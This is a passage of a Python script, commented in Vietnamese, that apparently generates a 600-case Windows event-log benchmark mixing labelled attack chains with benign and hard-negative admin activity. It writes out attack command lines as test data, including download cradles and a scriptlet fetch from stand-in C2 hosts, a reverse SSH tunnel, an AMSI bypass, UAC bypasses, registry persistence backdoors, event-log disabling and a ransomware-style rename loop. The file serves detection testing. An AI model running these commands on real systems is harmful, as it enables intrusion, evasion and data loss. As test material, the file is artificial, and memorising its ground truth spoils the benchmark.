        ("case_b2_att_11_wmi_event_persistence", "Persistence", "Chuỗi: Đăng ký WMI Event Subscription (__EventFilter & __CommandLineEventConsumer) tự chạy ngầm.", "T1546.003",
         [(4688, {"SubjectUserName": "attacker", "CommandLine": "wmic.exe /namespace:\"\\\\root\\subscription\" PATH __EventFilter CREATE Name=\"BypassFilter\", EventNamespace=\"root\\cimv2\", QueryLanguage=\"WQL\", Query=\"SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'\""})], []),
        ("case_b2_att_12_dll_search_order_hijack", "Persistence", "Chuỗi: Ghi đè DLL độc hại vào thư mục phần mềm nghiệp vụ để chiếm quyền khi ứng dụng mở.", "T1574.001",
         [(4688, {"SubjectUserName": "attacker", "CommandLine": "cmd.exe /c copy C:\\Temp\\malicious_version.dll \"C:\\Program Files\\AccountingApp\\version.dll\""})], []),
        ("case_b2_att_13_powerview_domain_trust", "Discovery", "Chuỗi: Sử dụng PowerView trinh sát quan hệ ủy thác Domain Trust và Forest Active Directory.", "T1482",
         [(4688, {"SubjectUserName": "attacker", "CommandLine": "powershell.exe -ep bypass -c \"Import-Module .\\PowerView.ps1; Get-NetDomainTrust; Get-NetForestDomain\""})],
         ["Import-Module .\\PowerView.ps1; Get-NetDomainTrust; Get-NetForestDomain"]),
        ("case_b2_att_14_ssh_tunneling_c2", "CommandAndControl", "Chuỗi: Thiết lập SSH Reverse Tunneling port 4444 vượt tường lửa nội bộ công ty.", "T1572",
         [(4688, {"SubjectUserName": "attacker", "CommandLine": "plink.exe -R 4444:127.0.0.1:3389 root@remote-c2.net -pw P@ssw0rd123 -N"})], []),
        ("case_b2_att_15_printnightmare_spooler", "PrivilegeEscalation", "Chuỗi: Khai thác lỗ hổng PrintNightmare tải driver máy in độc hại leo quyền SYSTEM.", "T1068",
         [(4688, {"SubjectUserName": "attacker", "CommandLine": "powershell.exe -c \"Invoke-Nightmare -DriverName 'PrintDriver' -Payload 'C:\\Users\\Public\\rev.dll'\""})],
         ["Invoke-Nightmare -DriverName 'PrintDriver' -Payload 'C:\\Users\\Public\\rev.dll'"]),
    ]

    # Ca 16-50: 35 chuỗi tấn công khác nhau (xem B2_CHAINS_16_50)
    for k, (slug, cat, desc, mitre, evs, scripts) in enumerate(B2_CHAINS_16_50, start=16):
        attack_multi_defs.append((f"case_b2_att_{k:02d}_{slug}", cat, desc, mitre, evs, scripts))

    for cid, cat, desc, mitre, sec_events_raw, ps_scripts in attack_multi_defs:
        sec = []
        rec = 3000
        for ev in sec_events_raw:
            rec += 1
            eid = ev[0]
            data = ev[1]
            sec.append(create_security_event_xml(eid, format_win_time(base_time), rec, data))
        ps = []
        for s in ps_scripts:
            rec += 1
            ps.append(create_powershell_event_xml(s, format_win_time(base_time), rec))
        manifests.append(write_case(target, cid, cat, "ALERT", desc, mitre, "Bài 2", sec, ps))

    # 150 Benign Multi-step Business Cases
    multi_benign_templates = [
        ("backup_pipeline", "Quy trình nén tệp tin sao lưu cơ sở dữ liệu và copy sang NAS.", [
            "powershell.exe -c Compress-Archive -Path C:\\DB_Data -DestinationPath C:\\Backup\\db.zip",
            "robocopy.exe C:\\Backup \\\\nas01\\sql_backup db.zip /Z",
            "cmd.exe /c echo Backup completed successfully > C:\\Backup\\status.log"
        ]),
        ("devops_deploy", "Quy trình DevOps: Pull mã nguồn -> Build npm -> Khởi động Docker Compose.", [
            "git.exe pull origin main",
            "npm.cmd run build",
            "docker.exe compose up -d"
        ]),
        ("it_admin_remote_support", "Quy trình IT Support: Kết nối RDP giờ hành chính -> Mở Compmgmt -> Restart Spooler.", [
            "mstsc.exe /v:192.168.1.55",
            "mmc.exe compmgmt.msc",
            "net.exe stop spooler",
            "net.exe start spooler"
        ]),
        ("nessus_security_audit", "Quy trình quét kiểm kê tài sản hệ thống tự động qua WMI định kỳ.", [
            "wmic.exe bios get serialnumber",
            "wmic.exe cpu get name,numberofcores",
            "wmic.exe os get caption,version"
        ]),
        ("onedrive_sync_flow", "Quy trình đồng bộ hóa dữ liệu đám mây OneDrive doanh nghiệp.", [
            "C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe /background",
            "attrib.exe +u C:\\Users\\user\\OneDrive\\Reports",
            "cmd.exe /c dir C:\\Users\\user\\OneDrive"
        ]),
        ("db_maintenance_sql", "Quy trình bảo trì CSDL SQL Server: Shrink log -> Checkdb -> Index rebuild.", [
            "sqlcmd.exe -S .\\SQLEXPRESS -E -Q \"DBCC CHECKDB (BillingDB)\"",
            "sqlcmd.exe -S .\\SQLEXPRESS -E -Q \"ALTER INDEX ALL ON Invoices REBUILD\""
        ]),
        ("network_monitoring", "Quy trình kiểm tra định tuyến và tình trạng card mạng máy chủ.", [
            "ipconfig.exe /flushdns",
            "ping.exe -n 2 8.8.8.8",
            "tracert.exe -d 1.1.1.1"
        ]),
        ("user_migration_flow", "Quy trình di chuyển hồ sơ người dùng máy tính cũ sang máy mới.", [
            "robocopy.exe C:\\Users\\OldUser C:\\Users\\NewUser /E /COPYALL /R:1 /W:1",
            "icacls.exe C:\\Users\\NewUser /grant NewUser:(OI)(CI)F"
        ]),
    ]

    for i in range(1, 151):
        idx_tmpl = (i - 1) % len(multi_benign_templates)
        tmpl_key, tmpl_desc, cmds = multi_benign_templates[idx_tmpl]
        cid = f"case_b2_norm_{i:03d}_{tmpl_key}"
        rec = 4000 + i * 10
        sec = []
        ps = []
        for c in cmds:
            rec += 1
            sec.append(create_security_event_xml(4688, format_win_time(base_time + timedelta(seconds=i)), rec, {
                "SubjectUserName": "corp_admin" if "admin" in tmpl_key else "dev_pipeline",
                "CommandLine": c,
                "NewProcessName": c.split()[0],
            }))
            if "powershell" in c.lower():
                ps.append(create_powershell_event_xml(c, format_win_time(base_time + timedelta(seconds=i)), rec))
        manifests.append(write_case(target, cid, "Benign", "NORMAL", tmpl_desc, "-", "Bài 2", sec, ps))

    with open(target / "danh_sach_ca_bai_2.csv", "w", newline="", encoding="utf-8") as f:
        w = csv.DictWriter(f, fieldnames=list(manifests[0].keys()))
        w.writeheader()
        w.writerows(manifests)
    print(f"[✓] Đã tạo thành công BÀI 2: {len(manifests)} ca kiểm thử ({len(attack_multi_defs)} Attack + {len(manifests)-len(attack_multi_defs)} Normal)")
    return manifests


# ==============================================================================
# BÀI 3: CHỐNG NHẬN DIỆN NHẦM DO NGƯỜI DÙNG VÔ Ý (Hard Negatives) - 200 CA
# ==============================================================================
def build_scenario_3():
    target = BENCH_DIR / "bai_3_nguoi_dung_vo_y"
    target.mkdir(parents=True, exist_ok=True)
    base_time = datetime(2026, 10, 26, 10, 0, 0)
    manifests = []

    # 50 Stealth / Obfuscated Attack Cases
    stealth_attacks = [
        ("case_b3_att_01_amsi_bypass_patch", "DefenseEvasion", "Vô hiệu hóa AMSI bằng in-memory patch AmsiUtils.amsiInitFailed.", "T1562.001",
         [(4688, {"SubjectUserName": "attacker", "CommandLine": "powershell.exe -c \"[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)\""})],
         ["[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)"]),
        ("case_b3_att_02_cmstp_uac_bypass", "PrivilegeEscalation", "Lợi dụng trình cài đặt mạng CMSTP.exe vượt qua UAC Leo quyền Administrator.", "T1548.002",
         [(4688, {"SubjectUserName": "operator", "CommandLine": "cmstp.exe /au C:\\Users\\Public\\uac_bypass.inf"})], []),
        ("case_b3_att_03_fodhelper_uac_bypass", "PrivilegeEscalation", "Lợi dụng fodhelper.exe đọc khóa Registry ms-settings leo quyền UAC ngầm.", "T1548.002",
         [(4688, {"SubjectUserName": "attacker", "CommandLine": "reg.exe add HKCU\\Software\\Classes\\ms-settings\\Shell\\Open\\command /d \"cmd.exe /c start calc.exe\" /f"}),
          (4688, {"SubjectUserName": "attacker", "CommandLine": "C:\\Windows\\System32\\fodhelper.exe"})], []),
        ("case_b3_att_04_eventvwr_msc_hijack", "PrivilegeEscalation", "Kỹ thuật UAC Bypass thông qua Eventvwr.exe hijack mscfile shell open.", "T1548.002",
         [(4688, {"SubjectUserName": "attacker", "CommandLine": "reg.exe add HKCU\\Software\\Classes\\mscfile\\shell\\open\\command /d \"powershell.exe -w hidden C:\\payload.ps1\" /f"})], []),
        ("case_b3_att_05_regsvr32_squiblydoo_remote", "DefenseEvasion", "Tấn công Squiblydoo nạp scriptlet từ domain c2 qua regsvr32.", "T1218.010",
         [(4688, {"SubjectUserName": "attacker", "CommandLine": "regsvr32.exe /s /n /u /i:http://malware-drop.com/beacon.sct scrobj.dll"})], []),
        ("case_b3_att_06_mshta_vbscript_inline", "Execution", "Thực thi payload VBScript inline thông qua tiện ích mshta.exe.", "T1218.005",
         [(4688, {"SubjectUserName": "attacker", "CommandLine": "mshta.exe vbscript:Execute(\"CreateObject(\"\"WScript.Shell\"\").Run \"\"powershell.exe -nop -c (New-Object Net.WebClient).DownloadString('http://c2.org/s.ps1')\"\",0:close\")"})], []),
        ("case_b3_att_07_rundll32_advpack_inf_exec", "DefenseEvasion", "Rundll32 gọi advpack.dll cài đặt payload thông qua INF file.", "T1218.011",
         [(4688, {"SubjectUserName": "attacker", "CommandLine": "rundll32.exe advpack.dll,LaunchINFSection C:\\Users\\Public\\stage.inf,DefaultInstall,1,"})], []),
        ("case_b3_att_08_in_memory_reflection_net", "Execution", "Nạp reflective assembly .NET trực tiếp vào bộ nhớ RAM qua [System.Reflection.Assembly]::Load.", "T1059.001",
         [(4688, {"SubjectUserName": "attacker", "CommandLine": "powershell.exe -c \"[System.Reflection.Assembly]::Load([System.Convert]::FromBase64String('TVqQAAMAAAAEAAAA...')).EntryPoint.Invoke($null,$null)\""})],
         ["[System.Reflection.Assembly]::Load([System.Convert]::FromBase64String('TVqQAAMAAAAEAAAA...')).EntryPoint.Invoke($null,$null)"]),
        ("case_b3_att_09_ransomware_extension_loop", "Impact", "Vòng lặp đổi tên hàng loạt tệp tin người dùng sang đuôi .locked tống tiền.", "T1486",
         [(4688, {"SubjectUserName": "attacker", "CommandLine": "powershell.exe -c \"Get-ChildItem -Path C:\\Users -Include *.docx,*.xlsx,*.pdf -Recurse | ForEach-Object { Rename-Item $_.FullName ($_.FullName + '.locked') }\""})],
         ["Get-ChildItem -Path C:\\Users -Include *.docx,*.xlsx,*.pdf -Recurse | ForEach-Object { Rename-Item $_.FullName ($_.FullName + '.locked') }"]),
        ("case_b3_att_10_net_stop_eventlog_disabled", "DefenseEvasion", "Dừng và vô hiệu hóa dịch vụ ghi nhật ký sự kiện Windows EventLog.", "T1562.002",
         [(4688, {"SubjectUserName": "attacker", "CommandLine": "sc.exe config eventlog start= disabled"}),
          (4688, {"SubjectUserName": "attacker", "CommandLine": "net.exe stop eventlog /y"})], []),
        ("case_b3_att_11_sticky_keys_backdoor", "Persistence", "Gán cmd.exe vào sethc.exe để mở backdoor màn hình khóa Windows.", "T1546.008",
         [(4688, {"SubjectUserName": "attacker", "CommandLine": "reg.exe add \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\sethc.exe\" /v Debugger /t REG_SZ /d \"C:\\windows\\system32\\cmd.exe\" /f"})], []),
        ("case_b3_att_12_appcertdlls_persistence", "Persistence", "Ghi tên DLL độc hại vào AppCertDlls để tự nạp cùng mọi tiến trình.", "T1546.009",
         [(4688, {"SubjectUserName": "attacker", "CommandLine": "reg.exe add \"HKLM\\System\\CurrentControlSet\\Control\\Session Manager\\AppCertDLLs\" /v CertHijack /t REG_SZ /d \"C:\\Windows\\Temp\\inject.dll\" /f"})], []),
        ("case_b3_att_13_shim_sdbinst_install", "Persistence", "Cài đặt cơ sở dữ liệu Shim tùy chỉnh qua sdbinst để hooking tiến trình.", "T1546.011",
         [(4688, {"SubjectUserName": "attacker", "CommandLine": "sdbinst.exe -q C:\\Users\\Public\\custom_shim.sdb"})], []),
        ("case_b3_att_14_com_hijack_clsid", "Persistence", "COM Object Hijacking: Ghi đè InprocServer32 trong HKCU CLSID.", "T1546.015",
         [(4688, {"SubjectUserName": "attacker", "CommandLine": "reg.exe add \"HKCU\\Software\\Classes\\CLSID\\{BCDE0395-E52F-467C-8E3D-C4579291692E}\\InprocServer32\" /ve /t REG_SZ /d \"C:\\Users\\Public\\com_payload.dll\" /f"})], []),
        ("case_b3_att_15_obfuscated_string_cradle", "Execution", "PowerShell làm rối chuỗi bằng ký tự backtick và ghép chuỗi d`o`w`n`l`o`a`d.", "T1059.001",
         [(4688, {"SubjectUserName": "attacker", "CommandLine": "powershell.exe -c \"$w = Ne`w-Ob`je`ct Ne`t.We`bCl`ie`nt; I`E`X $w.Do`wn`lo`adSt`ri`ng('http://c2.biz/obf.ps1')\""})],
         ["$w = Ne`w-Ob`je`ct Ne`t.We`bCl`ie`nt; I`E`X $w.Do`wn`lo`adSt`ri`ng('http://c2.biz/obf.ps1')"]),
    ]

    # Ca 16-50: 35 kỹ thuật né tránh / thực thi khác nhau (xem B3_EVASION_16_50)
    for k, (slug, cat, desc, mitre, evs, scripts) in enumerate(B3_EVASION_16_50, start=16):
        stealth_attacks.append((f"case_b3_att_{k:02d}_{slug}", cat, desc, mitre, evs, scripts))

    for cid, cat, desc, mitre, sec_cmds, ps_scripts in stealth_attacks:
        sec = []
        rec = 5000
        for cmd_item in sec_cmds:
            rec += 1
            sec.append(create_security_event_xml(cmd_item[0], format_win_time(base_time), rec, cmd_item[1]))
        ps = []
        for s in ps_scripts:
            rec += 1
            ps.append(create_powershell_event_xml(s, format_win_time(base_time), rec))
        manifests.append(write_case(target, cid, cat, "ALERT", desc, mitre, "Bài 3", sec, ps))

    # 150 Hard Negative Benign Cases (Người dùng vô ý / Quản trị IT)
    hard_negatives = [
        ("typo_logon_once", "Người dùng vô ý gõ nhầm mật khẩu 1 lần rồi đăng nhập thành công ngay sau đó.", [
            (4625, {"TargetUserName": "accountant_lan", "IpAddress": "192.168.1.45", "LogonType": "2"}),
            (4624, {"TargetUserName": "accountant_lan", "IpAddress": "192.168.1.45", "LogonType": "2"})
        ]),
        ("typo_admin_twice", "Quản trị viên gõ nhầm pass 2 lần do bật nhầm CapsLock rồi đăng nhập đúng.", [
            (4625, {"TargetUserName": "sysadmin_hung", "IpAddress": "192.168.1.10", "LogonType": "2"}),
            (4625, {"TargetUserName": "sysadmin_hung", "IpAddress": "192.168.1.10", "LogonType": "2"}),
            (4624, {"TargetUserName": "sysadmin_hung", "IpAddress": "192.168.1.10", "LogonType": "2"})
        ]),
        ("certutil_hashfile_sha256", "Kỹ sư dùng certutil.exe tính mã hash SHA256 để kiểm tra toàn vẹn tệp tin ISO.", [
            (4688, {"SubjectUserName": "dev_thang", "CommandLine": "certutil.exe -hashfile C:\\Downloads\\ubuntu-22.04.iso SHA256"})
        ]),
        ("it_create_new_employee", "Quản trị IT tạo tài khoản nhân viên mới hợp lệ theo yêu cầu phiếu hỗ trợ ticket.", [
            (4688, {"SubjectUserName": "it_admin", "CommandLine": "net.exe user nv_kinhdoanh_05 P@ssw0rd2026! /add"}),
            (4720, {"TargetUserName": "nv_kinhdoanh_05"})
        ]),
        ("powershell_curl_intranet", "PowerShell tải file cấu hình VPN nội bộ từ máy chủ mạng LAN an toàn.", [
            (4688, {"SubjectUserName": "employee", "CommandLine": "powershell.exe -c \"Invoke-WebRequest -Uri 'http://intranet.corp.local/vpn_config.ovpn' -OutFile 'C:\\VPN\\vpn.ovpn'\""})
        ]),
        ("powershell_profile_check", "Hệ thống kiểm tra sự tồn tại của tệp hồ sơ cá nhân PowerShell profile.ps1.", [
            (4688, {"SubjectUserName": "developer", "CommandLine": "powershell.exe -c \"Test-Path $PROFILE\""})
        ]),
        ("scheduled_task_file_not_found", "Tác vụ lập lịch định kỳ thất bại do không tìm thấy file script đích (lỗi cú pháp vô hại).", [
            (4688, {"SubjectUserName": "SYSTEM", "CommandLine": "cmd.exe /c \"C:\\Scripts\\old_cleanup.bat\""})
        ]),
        ("bitlocker_status_query", "Quản trị viên kiểm tra trạng thái mã hóa ổ đĩa BitLocker bằng manage-bde.", [
            (4688, {"SubjectUserName": "it_admin", "CommandLine": "manage-bde.exe -status C:"})
        ]),
        ("sfc_system_verify", "Chạy tiện ích System File Checker quét và khôi phục tệp hệ thống bị hỏng.", [
            (4688, {"SubjectUserName": "it_admin", "CommandLine": "sfc.exe /scannow"})
        ]),
        ("dism_restorehealth", "Chạy công cụ DISM sửa chữa kho ảnh hệ thống từ Windows Update.", [
            (4688, {"SubjectUserName": "it_admin", "CommandLine": "dism.exe /online /cleanup-image /restorehealth"})
        ]),
        ("gpupdate_force", "Thực hiện ép buộc cập nhật Group Policy máy trạm từ Active Directory.", [
            (4688, {"SubjectUserName": "user", "CommandLine": "gpupdate.exe /force"})
        ]),
        ("netsh_firewall_add_rule", "Thêm quy tắc tường lửa cho phép phần mềm máy in nội bộ giao tiếp port 9100.", [
            (4688, {"SubjectUserName": "it_admin", "CommandLine": "netsh.exe advfirewall firewall add rule name=\"InternalPrinter\" dir=in action=allow protocol=TCP localport=9100"})
        ]),
        ("wireshark_dumpcap_diag", "Kỹ sư mạng bắt gói tin nội bộ qua loopback để chẩn đoán lỗi phần mềm.", [
            (4688, {"SubjectUserName": "net_engineer", "CommandLine": "dumpcap.exe -i 1 -c 100 -w C:\\Temp\\diag.pcapng"})
        ]),
        ("sevenzip_compress_docs", "Nhân viên dùng 7-Zip nén tài liệu cá nhân để gửi email cho đối tác.", [
            (4688, {"SubjectUserName": "user", "CommandLine": "7z.exe a -tzip C:\\Backup\\docs.zip C:\\Users\\user\\Documents"})
        ]),
        ("auditpol_inspect_settings", "Kiểm tra chính sách ghi nhật ký sự kiện Windows Audit Policy hiện tại.", [
            (4688, {"SubjectUserName": "it_admin", "CommandLine": "auditpol.exe /get /category:*"})
        ]),
    ]

    for i in range(1, 151):
        idx_tmpl = (i - 1) % len(hard_negatives)
        tmpl_key, tmpl_desc, ev_list = hard_negatives[idx_tmpl]
        cid = f"case_b3_norm_{i:03d}_{tmpl_key}"
        rec = 6000 + i * 10
        sec = []
        ps = []
        for ev in ev_list:
            rec += 1
            eid = ev[0]
            data = ev[1]
            sec.append(create_security_event_xml(eid, format_win_time(base_time + timedelta(seconds=i)), rec, data))
            cmd_text = data.get("CommandLine", "")
            if "powershell" in cmd_text.lower():
                ps.append(create_powershell_event_xml(cmd_text, format_win_time(base_time + timedelta(seconds=i)), rec))
        manifests.append(write_case(target, cid, "HardNegative", "NORMAL", tmpl_desc, "-", "Bài 3", sec, ps))

    with open(target / "danh_sach_ca_bai_3.csv", "w", newline="", encoding="utf-8") as f:
        w = csv.DictWriter(f, fieldnames=list(manifests[0].keys()))
        w.writeheader()
        w.writerows(manifests)
    print(f"[✓] Đã tạo thành công BÀI 3: {len(manifests)} ca kiểm thử ({len(stealth_attacks)} Attack + {len(manifests)-len(stealth_attacks)} Normal)")
    return manifests


def main():
    import argparse
    parser = argparse.ArgumentParser(description="Sinh lại bộ dữ liệu benchmark 600 ca vào data_benchmark/.")
    parser.add_argument("--force", action="store_true",
                        help="Bắt buộc khi data_benchmark/ đã có dữ liệu: XOÁ bai_1/2/3 cũ rồi sinh lại")
    args = parser.parse_args()
    existing = [BENCH_DIR / s for s in ("bai_1_chu_ky_tinh", "bai_2_chuoi_da_buoc", "bai_3_nguoi_dung_vo_y")
                if (BENCH_DIR / s).is_dir()]
    if existing and not args.force:
        print(f"[!] {BENCH_DIR} đã có dữ liệu. Chạy lại với --force để XOÁ và sinh lại (số liệu benchmark cũ sẽ thay đổi).")
        return

    print("=" * 85)
    print("   BẮT ĐẦU TẠO BỘ DỮ LIỆU ĐÁNH GIÁ 600 CA (200 CA / MỖI BÀI TEST)")
    print("=" * 85)
    BENCH_DIR.mkdir(parents=True, exist_ok=True)

    for sub in ["bai_1_chu_ky_tinh", "bai_2_chuoi_da_buoc", "bai_3_nguoi_dung_vo_y"]:
        d = BENCH_DIR / sub
        if d.is_dir():
            shutil.rmtree(d, ignore_errors=True)

    m1 = build_scenario_1()
    m2 = build_scenario_2()
    m3 = build_scenario_3()

    all_600 = m1 + m2 + m3

    # Xuất file CSV Ground Truth tổng thể 600 ca
    gt_file = BENCH_DIR / "cases_ground_truth_600.csv"
    with open(gt_file, "w", newline="", encoding="utf-8") as f:
        w = csv.DictWriter(f, fieldnames=list(all_600[0].keys()))
        w.writeheader()
        w.writerows(all_600)

    print("=" * 85)
    print(f"[✓] HOÀN TẤT TẠO 600 CA KIỂM THỬ TRÊN 3 BÀI ĐỘC LẬP:")
    print(f"    ├─ Bài 1 (Atomic & Signatures)       : {len(m1)} ca (50 Attack + 150 Normal)")
    print(f"    ├─ Bài 2 (Multi-stage LotL Chains)   : {len(m2)} ca (50 Attack + 150 Normal)")
    print(f"    ├─ Bài 3 (Hard Negatives & Mistakes) : {len(m3)} ca (50 Attack + 150 Normal)")
    print(f"    └─ File Ground Truth tổng hợp 600 ca : {gt_file}")
    print("=" * 85)


if __name__ == "__main__":
    main()
